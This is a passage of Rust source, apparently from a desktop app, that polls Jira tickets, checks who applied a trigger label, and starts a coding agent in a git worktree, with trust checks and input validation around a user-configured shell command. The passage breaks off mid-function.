//! Ticket automation at run time: polls the recipe's JQL, checks who set the label, starts a run
//! (worktree, ticket file, start transition, prompt), posts the agent's questions as a Jira
//! comment, hands new comments back and moves the ticket to review once the branch has commits.
//! The web view drives the steps (it owns the terminals and the agent status); this module keeps
//! the run state in `automation.json` in the state folder (absolute worktree paths, issue keys,
//! comment ids; no ticket text, no tokens).
//!
//! Network: only the recipe's Jira site, and only if it is configured under Integrations.

use super::automation::{self as a, AnswerLabels, Recipe};
use super::jira::{self, Auth, JiraUser};
use super::{blocking, Integrations, Shared, R};
use crate::projects::ProjectStore;
use crate::trust::{self, Kind, TrustStore};
use crate::{git, repo_settings, reviews};
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};
use tauri::State;

/// Who set the label rarely changes; asked again after this (and always right before a start).
const LABEL_TTL: Duration = Duration::from_secs(10 * 60);
/// Comments of a ticket waiting for answers are read at most this often.
const ANSWER_EVERY: Duration = Duration::from_secs(60);
/// Tickets read per poll.
const MAX_TICKETS: usize = 50;
/// A custom worktree command is stopped after this.
const COMMAND_TIMEOUT: Duration = Duration::from_secs(5 * 60);
const VERSION: u32 = 1;
/// A failed start is not repeated automatically before this; the wait doubles with each failure.
const RETRY_FIRST: u64 = 5 * 60;
const RETRY_MAX: u64 = 6 * 60 * 60;
/// Held tickets remembered (oldest dropped first).
const MAX_HELD: usize = 500;
const NOT_TRUSTED: &str =
    "The automation recipe in .shellharbor/project.json is new or changed: review it and trust it first";

#[derive(Serialize, Deserialize, Debug, Clone, Copy, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub enum RunState {
    /// The agent works on the ticket.
    Running,
    /// Questions were posted to Jira; waiting for answers.
    Question,
    /// Commits ahead of the base and the agent is idle: ready for review.
    Done,
}

/// One ticket handed to an agent.
#[derive(Serialize, Deserialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Run {
    /// Main worktree of the project.
    pub project: String,
    pub site: String,
    pub key: String,
    pub summary: String,
    pub url: String,
    pub branch: String,
    pub base: Option<String>,
    pub worktree: String,
    /// Relative to the worktree.
    pub ticket_file: String,
    pub questions_file: String,
    pub agent: a::Agent,
    /// Terminal of the agent (daemon session id), once started.
    pub session: Option<u64>,
    pub state: RunState,
    /// Unix seconds.
    pub started_at: u64,
    /// Fingerprint of the questions file last posted (or found at the start).
    #[serde(default)]
    pub questions_seen: Option<String>,
    /// Comments ShellHarbor posted.
    #[serde(default)]
    pub own_comments: Vec<String>,
    /// Comments up to this id were handed on (or predate the questions).
    #[serde(default)]
    pub last_comment: u64,
    #[serde(default)]
    pub time_noted: bool,
    #[serde(default)]
    pub ahead: usize,
    /// Last problem (transition refused, comment failed); the run goes on.
    #[serde(default)]
    pub warning: Option<String>,
}

#[derive(Serialize, Deserialize, Debug, Clone, PartialEq, Default)]
#[serde(rename_all = "camelCase", default)]
pub struct AppSettings {
    /// Start prompt for recipes without their own; empty: the built-in one.
    pub default_prompt: String,
    pub answer_labels: AnswerLabels,
}

/// Why a ready ticket is not started automatically (a click still starts it).
#[derive(Serialize, Deserialize, Debug, Clone, Copy, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub enum Hold {
    /// Its run was dismissed.
    Dismissed,
    /// Its run was done and its worktree removed.
    Finished,
    /// The last start failed; tried again automatically after a growing wait.
    Failed,
}

#[derive(Serialize, Deserialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
struct Held {
    project: String,
    key: String,
    hold: Hold,
    /// Unix seconds.
    at: u64,
    #[serde(default)]
    failures: u32,
}

#[derive(Serialize, Deserialize, Debug, Clone, PartialEq, Default)]
#[serde(rename_all = "camelCase")]
struct Stored {
    version: u32,
    #[serde(default)]
    settings: AppSettings,
    #[serde(default)]
    runs: Vec<Run>,
    /// Tickets not started automatically again.
    #[serde(default)]
    held: Vec<Held>,
}

fn retry_after(failures: u32) -> u64 {
    RETRY_FIRST
        .saturating_mul(1 << failures.saturating_sub(1).min(16))
        .min(RETRY_MAX)
}

fn put_hold(d: &mut Stored, project: &str, key: &str, hold: Hold, at: u64) {
    let failures = d
        .held
        .iter()
        .find(|h| h.project == project && h.key == key && h.hold == Hold::Failed)
        .map_or(0, |h| h.failures);
    d.held.retain(|h| !(h.project == project && h.key == key));
    d.held.push(Held {
        project: project.to_string(),
        key: key.to_string(),
        hold,
        at,
        failures: if hold == Hold::Failed { failures + 1 } else { 0 },
    });
    if d.held.len() > MAX_HELD {
        let extra = d.held.len() - MAX_HELD;
        d.held.drain(..extra);
    }
}

/// A ticket the recipe found and the label check allowed.
#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct ReadyTicket {
    pub site: String,
    pub key: String,
    pub summary: String,
    pub url: String,
    pub status: String,
    /// Who added the label (display name), if known.
    pub labeled_by: Option<String>,
    /// Not started automatically (dismissed, finished or failed before).
    pub held: Option<Hold>,
}

/// A ticket the JQL found but the label check refused.
#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Skipped {
    pub key: String,
    pub reason: String,
}

#[derive(Debug, Clone, Default)]
struct Polled {
    ready: Vec<ReadyTicket>,
    skipped: Vec<Skipped>,
    error: Option<String>,
    at: u64,
}

/// A project's automation as the UI shows it.
#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct ProjectAutomation {
    pub project: String,
    pub enabled: bool,
    pub start_mode: a::StartMode,
    pub max_parallel: u32,
    pub time_limit_minutes: u32,
    pub end_action: a::EndAction,
    /// The user trusted this version of the recipe; else nothing is polled or started.
    pub trusted: bool,
    /// The recipe cannot be read.
    pub recipe_error: Option<String>,
    pub ready: Vec<ReadyTicket>,
    pub skipped: Vec<Skipped>,
    pub poll_error: Option<String>,
    /// Unix seconds of the last poll; 0: not yet.
    pub polled_at: u64,
}

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Overview {
    /// Projects with a recipe.
    pub projects: Vec<ProjectAutomation>,
    pub runs: Vec<Run>,
}

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct RecipeView {
    /// With defaults filled in.
    pub recipe: Recipe,
    /// `project.json` has an `automation` entry.
    pub configured: bool,
    pub error: Option<String>,
    /// The JQL in effect.
    pub jql: String,
    pub default_prompt: String,
    /// SHA-256 of the `automation` block (empty without one), for `automation_trust`.
    pub hash: String,
    pub trusted: bool,
}

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct SettingsView {
    pub settings: AppSettings,
    pub builtin_prompt: String,
    pub builtin_labels: AnswerLabels,
}

/// What the web view needs to start the agent.
#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct StartPlan {
    pub run: Run,
    pub prompt: String,
}

#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct CheckResult {
    pub run: Run,
    /// Questions were posted just now.
    pub posted: bool,
    /// New comments for the agent's session, oldest first. `lastComment` moves on only once the
    /// web view reports them delivered (`automation_delivered`).
    pub answers: Vec<Answer>,
    /// The time limit was reached just now.
    pub time_limit: bool,
}

/// A Jira comment to hand to the agent.
#[derive(Serialize, Debug, Clone, PartialEq)]
#[serde(rename_all = "camelCase")]
pub struct Answer {
    /// Comment id (number).
    pub id: u64,
    pub author: String,
    pub text: String,
    /// The author is allowed by the label rule: typed with Enter. Else only inserted.
    pub send: bool,
}

/// Who added the label (display name, if known), or why the ticket is refused.
type LabelCheck = Result<Option<String>, String>;

pub struct AutomationState {
    file: PathBuf,
    data: Mutex<Stored>,
    polled: Mutex<HashMap<String, Polled>>,
    /// `site key` → (when, allowed: labeled by / refused: reason).
    labels: Mutex<HashMap<String, (Instant, LabelCheck)>>,
    starting: Mutex<HashSet<String>>,
    answers_at: Mutex<HashMap<String, Instant>>,
}

fn now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs())
        .unwrap_or(0)
}

impl AutomationState {
    pub fn load(file: PathBuf) -> Self {
        let data = std::fs::read(&file)
            .ok()
            .and_then(|b| serde_json::from_slice::<Stored>(&b).ok())
            .filter(|s| s.version == VERSION)
            .unwrap_or(Stored {
                version: VERSION,
                ..Stored::default()
            });
        AutomationState {
            file,
            data: Mutex::new(data),
            polled: Mutex::default(),
            labels: Mutex::default(),
            starting: Mutex::default(),
            answers_at: Mutex::default(),
        }
    }

    fn save(&self, d: &Stored) -> R<()> {
        if let Some(dir) = self.file.parent() {
            std::fs::create_dir_all(dir).map_err(|e| e.to_string())?;
        }
        let tmp = self.file.with_extension("json.tmp");
        let mut text = serde_json::to_vec_pretty(d).map_err(|e| e.to_string())?;
        text.push(b'\n');
        std::fs::write(&tmp, text).map_err(|e| e.to_string())?;
        std::fs::rename(&tmp, &self.file).map_err(|e| e.to_string())
    }

    fn settings(&self) -> AppSettings {
        self.data.lock().unwrap().settings.clone()
    }

    fn run(&self, key: &str) -> R<Run> {
        self.data
            .lock()
            .unwrap()
            .runs
            .iter()
            .find(|r| r.key == key)
            .cloned()
            .ok_or_else(|| format!("{key}: no automation run"))
    }

    /// Changes a run and saves; returns the changed run.
    fn update(&self, key: &str, f: impl FnOnce(&mut Run)) -> R<Run> {
        let mut d = self.data.lock().unwrap();
        let r = d
            .runs
            .iter_mut()
            .find(|r| r.key == key)
            .ok_or_else(|| format!("{key}: no automation run"))?;
        f(r);
        let out = r.clone();
        self.save(&d)?;
        Ok(out)
    }

    /// Runs, without those whose worktree was removed (their tickets are held).
    fn runs(&self) -> Vec<Run> {
        let mut d = self.data.lock().unwrap();
        let (kept, gone): (Vec<Run>, Vec<Run>) = std::mem::take(&mut d.runs)
            .into_iter()
            .partition(|r| Path::new(&r.worktree).is_dir());
        d.runs = kept;
        if !gone.is_empty() {
            for r in &gone {
                let hold = if r.state == RunState::Done {
                    Hold::Finished
                } else {
                    Hold::Dismissed
                };
                put_hold(&mut d, &r.project, &r.key, hold, now());
            }
            let _ = self.save(&d);
        }
        d.runs.clone()
    }

    /// Forgets a run; its ticket is not started automatically again.
    fn dismiss(&self, key: &str) -> R<()> {
        let mut d = self.data.lock().unwrap();
        let gone: Vec<Run> = d.runs.iter().filter(|r| r.key == key).cloned().collect();
        d.runs.retain(|r| r.key != key);
        for r in gone {
            put_hold(&mut d, &r.project, &r.key, Hold::Dismissed, now());
        }
        self.save(&d)
    }

    /// Why the ticket is not started automatically at `at`, if it is held.
    fn held(&self, project: &str, key: &str, at: u64) -> Option<Hold> {
        self.data
            .lock()
            .unwrap()
            .held
            .iter()
            .find(|h| h.project == project && h.key == key)
            .filter(|h| h.hold != Hold::Failed || at < h.at.saturating_add(retry_after(h.failures)))
            .map(|h| h.hold)
    }

    fn note_failure(&self, project: &str, key: &str, at: u64) -> R<()> {
        let mut d = self.data.lock().unwrap();
        put_hold(&mut d, project, key, Hold::Failed, at);
        self.save(&d)
    }

    /// A started ticket is no longer held.
    fn release(&self, project: &str, key: &str) -> R<()> {
        let mut d = self.data.lock().unwrap();
        let before = d.held.len();
        d.held.retain(|h| !(h.project == project && h.key == key));
        if d.held.len() != before {
            self.save(&d)?;
        }
        Ok(())
    }
}

type Auto<'a> = State<'a, Arc<AutomationState>>;
type Trust<'a> = State<'a, Arc<TrustStore>>;

// ---------- recipes ----------

/// The project's recipe with the hash of its `automation` block: `Ok(None)` without one; an
/// error if it cannot be read.
fn load_recipe_hashed(project: &str) -> R<Option<(Recipe, String)>> {
    let (settings, warning) = repo_settings::load_project(Path::new(project));
    if let Some(w) = warning {
        return Err(w);
    }
    Ok(a::parse_recipe(&settings.automation)?.map(|r| (r, trust::hash(&settings.automation))))
}

/// The recipe if the user trusted this version of it (it comes from the repository);
/// `Ok(None)` without one.
fn trusted_recipe(trust: &TrustStore, project: &str) -> R<Option<Recipe>> {
    match load_recipe_hashed(project)? {
        None => Ok(None),
        Some((r, h)) if trust.is_trusted(project, Kind::Automation, &h) => Ok(Some(r)),
        Some(_) => Err(NOT_TRUSTED.into()),
    }
}

fn enabled_recipe(trust: &TrustStore, project: &str) -> R<Recipe> {
    match trusted_recipe(trust, project)? {
        Some(r) if r.enabled => Ok(r),
        _ => Err("The ticket automation is off for this project".into()),
    }
}

fn known_project(projects: &ProjectStore, project: &str) -> R<()> {
    if projects.paths().iter().any(|p| p == project) {
        Ok(())
    } else {
        Err("Unknown project".into())
    }
}

/// The recipe's site (or the first configured one) with its credentials and own account id.
fn site_auth(s: &Integrations, recipe: &Recipe) -> R<(Auth, Option<String>)> {
    let sites = s.jira_sites();
    let site = if recipe.site.is_empty() {
        sites.first().ok_or("No Jira site is configured under Integrations")?
    } else {
        sites
            .iter()
            .find(|j| j.site == recipe.site)
            .ok_or_else(|| format!("{} is not configured under Integrations", recipe.site))?
    };
    let auth = s.jira_auth_required(&site.site)?;
    Ok((auth, site.account_id.clone()))
}

// ---------- label check ----------

async fn check_label(
    st: &AutomationState,
    s: &Integrations,
    auth: &Auth,
    recipe: &Recipe,
    me: Option<&str>,
    key: &str,
    fresh: bool,
) -> R<LabelCheck> {
    if recipe.label_set_by == a::LabelSetBy::Anyone {
        return Ok(Ok(None));
    }
    let cache_key = format!("{} {key}", auth.site);
    if !fresh {
        if let Some((at, v)) = st.labels.lock().unwrap().get(&cache_key) {
            if at.elapsed() < LABEL_TTL {
                return Ok(v.clone());
            }
        }
    }
    let author: Option<JiraUser> = jira::label_author(&s.client, auth, key, &recipe.label).await?;
    let v = a::label_allowed(recipe.label_set_by, &recipe.label_accounts, author.as_ref(), me)
        .map(|()| author.map(|u| u.display_name))
        .map_err(str::to_string);
    st.labels.lock().unwrap().insert(cache_key, (Instant::now(), v.clone()));
    Ok(v)
}

// ---------- worktree ----------

/// Runs the recipe's worktree command in the main worktree through the login shell.
fn run_command(project: &str, command: &str) -> R<()> {
    #[cfg(windows)]
    let mut c = {
        let mut c = std::process::Command::new("cmd");
        c.args(["/C", command]);
        c
    };
    #[cfg(not(windows))]
    let mut c = {
        let shell = std::env::var("SHELL")
            .ok()
            .filter(|s| !s.is_empty())
            .unwrap_or("/bin/sh".into());
        let mut c = std::process::Command::new(shell);
        c.args(["-l", "-c", command]);
        c
    };
    let mut child = c
        .current_dir(project)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .map_err(|e| format!("Worktree command: {e}"))?;
    let mut stderr = child.stderr.take();
    let reader = std::thread::spawn(move || {
        let mut s = String::new();
        if let Some(e) = stderr.as_mut() {
            let _ = e.read_to_string(&mut s);
        }
        s
    });
    let deadline = Instant::now() + COMMAND_TIMEOUT;
    let status = loop {
        if let Some(st) = child.try_wait().map_err(|e| e.to_string())? {
            break st;
        }
        if Instant::now() > deadline {
            let _ = child.kill();
            let _ = child.wait();
            return Err("Worktree command: no result after 5 minutes, stopped".into());
        }
        std::thread::sleep(Duration::from_millis(200));
    };
    let err = reader.join().unwrap_or_default();
    if status.success() {
        return Ok(());
    }
    let tail: String = err
        .trim()
        .chars()
        .rev()
        .take(400)
        .collect::<Vec<_>>()
        .into_iter()
        .rev()
        .collect();
    Err(format!("Worktree command failed ({status}): {tail}"))
}

fn worktree_of(project: &str, branch: &str) -> R<Option<String>> {
    Ok(git::worktrees(project)?
        .into_iter()
        .find(|w| w.branch.as_deref() == Some(branch))
        .map(|w| w.path))
}

/// The worktree of the run's branch: an existing one, else made by the recipe's command or by
/// ShellHarbor (`<parent>/<repo>.worktrees/<branch>` from the default base).
fn make_worktree(project: &str, recipe: &Recipe, key: &str, branch: &str, base: Option<&str>) -> R<String> {
    if let Some(p) = worktree_of(project, branch)? {
        return Ok(p);
    }
    if recipe.worktree_command.is_empty() {
        let path = git::suggest_path(project, branch);
        if Path::new(&path).exists() {
            return Err(format!("{path} exists already"));
        }
        let exists = git::git(
            project,
            &["rev-parse", "--verify", "-q", &format!("refs/heads/{branch}")],
        )
        .is_ok();
        git::add_worktree(project, &path, branch, !exists, base)?;
        return Ok(worktree_of(project, branch)?.unwrap_or(path));
    }
    // Everything that goes into the shell command is checked: key, branch (slug) and base.
    if !jira::is_issue_key(key) || !a::plain_branch(branch) {
        return Err(format!("Not usable for the worktree command: {key} / {branch}"));
    }
    if let Some(b) = base.filter(|b| !a::plain_branch(b)) {
        return Err(format!("Not a usable base branch for the worktree command: {b}"));
    }
    let slug = branch.rsplit('/').next().unwrap_or(branch);
    let cmd = a::render(
        &recipe.worktree_command,
        &[
            ("key", key),
            ("branch", branch),
            ("slug", slug),
            ("base", base.unwrap_or("")),
        ],
    );
    run_command(project, &cmd)?;
    worktree_of(project, branch)?
        .ok_or_else(|| format!("The worktree command finished, but no worktree has the branch {branch}"))
}

// ---------- transitions ----------

/// Moves the ticket if the recipe names a status; a refusal becomes a warning.
async fn transition(s: &Integrations, auth: &Auth, key: &str, target: &str) -> Option<String> {
    if target.is_empty() {
        return None;
    }
    jira::transition_to(&s.client, auth, key, target)
        .await
        .err()
        .map(|e| format!("Jira status \"{target}\": {e}"))
}

// ---------- commands ----------

#[tauri::command]
pub async fn automation_settings(st: Auto<'_>) -> R<SettingsView> {
    Ok(SettingsView {
        settings: st.settings(),
        builtin_prompt: a::DEFAULT_PROMPT.into(),
        builtin_labels: a::effective_labels(&AnswerLabels::default(), &AnswerLabels::default()),
    })
}

#[tauri::command]
pub async fn automation_save_settings(st: Auto<'_>, settings: AppSettings) -> R<SettingsView> {
    {
        let mut d = st.data.lock().unwrap();
        d.settings = AppSettings {
            default_prompt: if settings.default_prompt.trim().is_empty() {
                String::new()
            } else {
                settings.default_prompt.trim_end().to_string()
            },
            answer_labels: AnswerLabels {
                developer: settings.answer_labels.developer.trim().to_string(),
                requester: settings.answer_labels.requester.trim().to_string(),
            },
        };
        st.save(&d)?;
    }
    automation_settings(st).await
}

fn recipe_view(st: &AutomationState, trust: &TrustStore, project: &str) -> RecipeView {
    let default_prompt = Some(st.settings().default_prompt)
        .filter(|p| !p.is_empty())
        .unwrap_or_else(|| a::DEFAULT_PROMPT.into());
    let (recipe, configured, error, hash) = match load_recipe_hashed(project) {
        Ok(Some((r, h))) => (r, true, None, h),
        Ok(None) => (Recipe::default(), false, None, String::new()),
        Err(e) => (Recipe::default(), true, Some(e), String::new()),
    };
    RecipeView {
        jql: recipe.effective_jql(),
        trusted: !hash.is_empty() && trust.is_trusted(project, Kind::Automation, &hash),
        recipe,
        configured,
        error,
        default_prompt,
        hash,
    }
}

#[tauri::command]
pub async fn automation_recipe(
    st: Auto<'_>,
    t: Trust<'_>,
    p: State<'_, ProjectStore>,
    project: String,
) -> R<RecipeView> {
    known_project(&p, &project)?;
    Ok(recipe_view(&st, &t, &project))
}

/// Trusts the recipe the user was shown; refused if it changed since (`hash` from the view).
#[tauri::command]
pub async fn automation_trust(
    st: Auto<'_>,
    t: Trust<'_>,
    p: State<'_, ProjectStore>,
    project: String,
    hash: String,
) -> R<RecipeView> {
    known_project(&p, &project)?;
    match load_recipe_hashed(&project)? {
        Some((_, h)) if h == hash => t.trust(&project, Kind::Automation, &h)?,
        _ => return Err("The recipe changed in the meantime: review it again".into()),
    }
    st.polled.lock().unwrap().remove(&project);
    Ok(recipe_view(&st, &t, &project))
}

/// Saves the recipe into `.shellharbor/project.json` (`None` removes it).
#[tauri::command]
pub async fn automation_save_recipe(
    st: Auto<'_>,
    t: Trust<'_>,
    p: State<'_, ProjectStore>,
    project: String,
    recipe: Option<Recipe>,
) -> R<RecipeView> {
    known_project(&p, &project)?;
    let value = match recipe {
        Some(r) => serde_json::to_value(r.validated()?).map_err(|e| e.to_string())?,
        None => serde_json::Value::Null,
    };
    let saved = repo_settings::update_project(Path::new(&project), |s| s.automation = value)?;
    // Written by the user in the recipe dialog, which shows every field.
    if !saved.automation.is_null() {
        t.trust(&project, Kind::Automation, &trust::hash(&saved.automation))?;
    }
    st.polled.lock().unwrap().remove(&project);
    Ok(recipe_view(&st, &t, &project))
}

fn project_view(project: &str, recipe: R<Recipe>, trusted: bool, polled: Option<&Polled>) -> ProjectAutomation {
    let (r, error) = match recipe {
        Ok(r) => (r, None),
        Err(e) => (Recipe::default(), Some(e)),
    };
    let p = polled.cloned().unwrap_or_default();
    ProjectAutomation {
        project: project.to_string(),
        enabled: r.enabled && error.is_none(),
        start_mode: r.start_mode,
        max_parallel: r.max_parallel,
        time_limit_minutes: r.time_limit_minutes,
        end_action: r.end_action,
        trusted,
        recipe_error: error,
        ready: if r.enabled && trusted { p.ready } else { vec![] },
        skipped: if r.enabled && trusted { p.skipped } else { vec![] },
        poll_error: p.error,
        polled_at: p.at,
    }
}

/// Drops tickets that got a run since the poll and marks held ones.
fn annotate(st: &AutomationState, v: &mut ProjectAutomation, runs: &[Run]) {
    v.ready.retain(|t| !runs.iter().any(|r| r.key == t.key));
    let at = now();
    for t in &mut v.ready {
        t.held = st.held(&v.project, &t.key, at);
    }
}

/// Recipes, the last poll's tickets and the runs; no network.
#[tauri::command]
pub async fn automation_overview(st: Auto<'_>, t: Trust<'_>, p: State<'_, ProjectStore>) -> R<Overview> {
    let paths = p.paths();
    let (st, t) = (st.inner().clone(), t.inner().clone());
    blocking(move || {
        let runs = st.runs();
        let polled = st.polled.lock().unwrap().clone();
        let projects = paths
            .iter()
            .filter_map(|path| match load_recipe_hashed(path) {
                Ok(None) => None,
                Ok(Some((r, h))) => {
                    let trusted = t.is_trusted(path, Kind::Automation, &h);
                    Some(project_view(path, Ok(r), trusted, polled.get(path)))
                }
                Err(e) => Some(project_view(path, Err(e), false, polled.get(path))),
            })
            .map(|mut v| {
                annotate(&st, &mut v, &runs);
                v
            })
            .collect();
        Ok(Overview { projects, runs })
    })
    .await
}

/// Asks Jira for the recipe's tickets and checks who set the label (only the leading window).
#[tauri::command]
pub async fn automation_poll(
    s: Shared<'_>,
    st: Auto<'_>,
    t: Trust<'_>,
    p: State<'_, ProjectStore>,
    project: String,
) -> R<ProjectAutomation> {
    known_project(&p, &project)?;
    let (s, st) = (s.inner().clone(), st.inner().clone());
    let recipe = {
        let project = project.clone();
        blocking(move || load_recipe_hashed(&project)).await
    };
    let recipe = match recipe {
        Ok(Some((r, h))) if t.is_trusted(&project, Kind::Automation, &h) && r.enabled => r,
        // Not trusted: not even the JQL from the repository is sent.
        Ok(Some((r, h))) => {
            let trusted = t.is_trusted(&project, Kind::Automation, &h);
            return Ok(project_view(&project, Ok(r), trusted, None));
        }
        Ok(None) => return Ok(project_view(&project, Ok(Recipe::default()), false, None)),
        Err(e) => return Ok(project_view(&project, Err(e), false, None)),
    };
    let result = poll(&s, &st, &recipe).await;
    let polled = match result {
        Ok((ready, skipped)) => Polled {
            ready,
            skipped,
            error: None,
            at: now(),
        },
        Err(e) => {
            // Keep the last tickets; show the error next to them.
            let old = st.polled.lock().unwrap().get(&project).cloned().unwrap_or_default();
            Polled {
                error: Some(e),
                at: now(),
                ..old
            }
        }
    };
    st.polled.lock().unwrap().insert(project.clone(), polled.clone());
    let runs = st.runs();
    let mut v = project_view(&project, Ok(recipe), true, Some(&polled));
    annotate(&st, &mut v, &runs);
    Ok(v)
}

async fn poll(s: &Arc<Integrations>, st: &AutomationState, recipe: &Recipe) -> R<(Vec<ReadyTicket>, Vec<Skipped>)> {
    let (auth, me) = {
        let (s, r) = (s.clone(), recipe.clone());
        blocking(move || site_auth(&s, &r)).await?
    };
    let issues = jira::search_jql_raw(&s.client, &auth, &recipe.effective_jql(), MAX_TICKETS).await?;
    let running: HashSet<String> = st.runs().into_iter().map(|r| r.key).collect();
    let (mut ready, mut skipped) = (Vec::new(), Vec::new());
    for i in issues {
        if running.contains(&i.key) || i.category == "done" {
            continue;
        }
        match check_label(st, s, &auth, recipe, me.as_deref(), &i.key, false).await? {
            Ok(labeled_by) => ready.push(ReadyTicket {
                site: i.site,
                key: i.key,
                summary: i.summary,
                url: i.url,
                status: i.status,
                labeled_by,
                held: None,
            }),
            Err(reason) => skipped.push(Skipped { key: i.key, reason }),
        }
    }
    Ok((ready, skipped))
}

/// Starts a run: checks the label again, creates the worktree, writes the ticket file, moves
/// the ticket to the start status and returns the prompt. The web view then opens the terminal.
/// Only with a trusted recipe; `auto` (no click) only in automatic mode and for tickets that are
/// not held. A failed start holds the ticket; a successful one releases it.
#[tauri::command]
pub async fn automation_start(
    s: Shared<'_>,
    st: Auto<'_>,
    t: Trust<'_>,
    p: State<'_, ProjectStore>,
    project: String,
    key: String,
    auto: bool,
) -> R<StartPlan> {
    known_project(&p, &project)?;
    a::checked_key(&key)?;
    let (s, st, t) = (s.inner().clone(), st.inner().clone(), t.inner().clone());
    let recipe = {
        let project = project.clone();
        blocking(move || enabled_recipe(&t, &project)).await?
    };
    if auto {
        if recipe.start_mode != a::StartMode::Automatic {
            return Err(format!("{key}: the recipe starts tickets by click"));
        }
        if let Some(h) = st.held(&project, &key, now()) {
            return Err(format!("{key} is not started automatically ({h:?}); start it by click"));
        }
    }
    if st.runs().iter().any(|r| r.key == key) {
        return Err(format!("{key} has a run already"));
    }
    if !st.starting.lock().unwrap().insert(key.clone()) {
        return Err(format!("{key} is being started"));
    }
    let result = start(&s, &st, recipe, &project, &key).await;
    st.starting.lock().unwrap().remove(&key);
    match &result {
        Ok(_) => st.release(&project, &key)?,
        Err(_) => st.note_failure(&project, &key, now())?,
    }
    result
}

async fn start(
    s: &Arc<Integrations>,
    st: &Arc<AutomationState>,
    recipe: Recipe,
    project: &str,
    key: &str,
) -> R<StartPlan> {
    let (auth, me) = {
        let (s, r) = (s.clone(), recipe.clone());
        blocking(move || site_auth(&s, &r)).await?
    };
    if let Err(reason) = check_label(st, s, &auth, &recipe, me.as_deref(), key, true).await? {
        return Err(format!("{key} not started: {reason}"));
    }
    let (issue, description) = jira::issue_with_description(&s.client, &auth, key).await?;
    let branch = a::render_branch(&recipe.branch, &issue.key, &issue.summary);
    if !a::plain_branch(&branch) {
        return Err(format!("Not a usable branch name: {branch}"));
    }
    let questions_file = a::render(&recipe.questions_file, &[("key", &issue.key)]);
    let settings = st.settings();
    let labels = a::effective_labels(&recipe.answer_labels, &settings.answer_labels);
    let template = [recipe.prompt.as_str(), settings.default_prompt.as_str()]
        .into_iter()
        .find(|t| !t.trim().is_empty())
        .unwrap_or(a::DEFAULT_PROMPT)
        .to_string();

    let (worktree, base, ticket_file, questions_seen) = {
        let (project, recipe, key, branch, qf) = (
            project.to_string(),
            recipe.clone(),
            issue.key.clone(),
            branch.clone(),
            questions_file.clone(),
        );
        let content = jira::ticket_markdown(&issue, &description);
        blocking(move || {
            let base = git::worktree_defaults(&project).base;
            let wt = make_worktree(&project, &recipe, &key, &branch, base.as_deref())?;
            let ticket = jira::write_ticket_file(Path::new(&wt), &key, &content)?;
            let q = Path::new(&wt).join(&qf);
            // An old questions file (a run before) is not news.
            let seen = q.is_file().then(|| reviews::fingerprint(&q));
            Ok((wt, base, ticket, seen))
        })
        .await?
    };

    let warning = transition(s, &auth, &issue.key, &recipe.transitions.start).await;
    let prompt = a::agent_prompt(&a::render_prompt(
        &template,
        &a::PromptVars {
            key: &issue.key,
            summary: &issue.summary,
            url: &issue.url,
            ticket_file: &ticket_file,
            questions_file: &questions_file,
            branch: &branch,
            labels: &labels,
        },
    ));
    let run = Run {
        project: project.to_string(),
        site: auth.site.clone(),
        key: issue.key.clone(),
        summary: issue.summary.clone(),
        url: issue.url.clone(),
        branch,
        base,
        worktree,
        ticket_file,
        questions_file,
        agent: recipe.agent,
        session: None,
        state: RunState::Running,
        started_at: now(),
        questions_seen,
        own_comments: vec![],
        last_comment: 0,
        time_noted: false,
        ahead: 0,
        warning,
    };
    {
        let mut d = st.data.lock().unwrap();
        d.runs.retain(|r| r.key != run.key);
        d.runs.push(run.clone());
        st.save(&d)?;
    }
    Ok(StartPlan { run, prompt })
}

/// Remembers the terminal the agent runs in.
#[tauri::command]
pub async fn automation_attach(st: Auto<'_>, key: String, session: u64) -> R<Run> {
    st.update(&key, |r| r.session = Some(session))
}

/// Forgets a run (the worktree stays).
#[tauri::command]
pub async fn automation_dismiss(st: Auto<'_>, key: String) -> R<()> {
    st.dismiss(&key)
}

/// Looks at a run: new questions are posted, answers collected, the time limit checked.
#[tauri::command]
pub async fn automation_check(s: Shared<'_>, st: Auto<'_>, t: Trust<'_>, key: String) -> R<CheckResult> {
    let (s, st, t) = (s.inner().clone(), st.inner().clone(), t.inner().clone());
    let run = st.run(&key)?;
    let mut out = CheckResult {
        run: run.clone(),
        posted: false,
        answers: vec![],
        time_limit: false,
    };
    if run.state == RunState::Done {
        return Ok(out);
    }
    let recipe = {
        let (project, t) = (run.project.clone(), t.clone());
        blocking(move || trusted_recipe(&t, &project))
            .await?
            .unwrap_or_default()
    };
    if recipe.time_limit_minutes > 0
        && !run.time_noted
        && now().saturating_sub(run.started_at) >= u64::from(recipe.time_limit_minutes) * 60
    {
        out.run = st.update(&key, |r| r.time_noted = true)?;
        out.time_limit = true;
    }

    let file = Path::new(&run.worktree).join(&run.questions_file);
    let (text, print) = {
        let file = file.clone();
        let (wt, rel) = (run.worktree.clone(), run.questions_file.clone());
        blocking(move || {
            // Never read through a link the repository brings (it could point at shell history).
            let linked = crate::repo_settings::reject_links(Path::new(&wt), Path::new(&rel)).is_err();
            Ok(match std::fs::read_to_string(&file) {
                Ok(t) if !linked && !t.trim().is_empty() => (Some(t), Some(reviews::fingerprint(&file))),
                _ => (None, None),
            })
        })
        .await?
    };
    let auth = || {
        let (s, site) = (s.clone(), run.site.clone());
